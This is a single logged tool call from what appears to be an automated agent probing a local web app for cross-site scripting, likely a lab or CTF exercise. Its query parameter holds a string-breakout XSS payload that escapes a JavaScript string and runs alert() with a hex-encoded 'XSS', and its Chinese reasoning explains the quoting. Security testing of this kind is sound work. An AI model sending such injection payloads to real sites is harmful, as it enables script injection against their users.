# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 闭合串后alert参数用双引号包裹避免裸反斜杠语法错误

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 输出 alert(\"\\x58\\x53\\x53\") 合法JS并弹窗XSS","directly_call_identifier":"backslash_breakout_alert_string","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"alert","method":"GET","query-params":"name=\\\";alert(\\\"\\\\x58\\\\x53\\\\x53\\\")//","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32778/page"},"human_readable_thought":"闭合串后alert参数用双引号包裹避免裸反斜杠语法错误"}
```

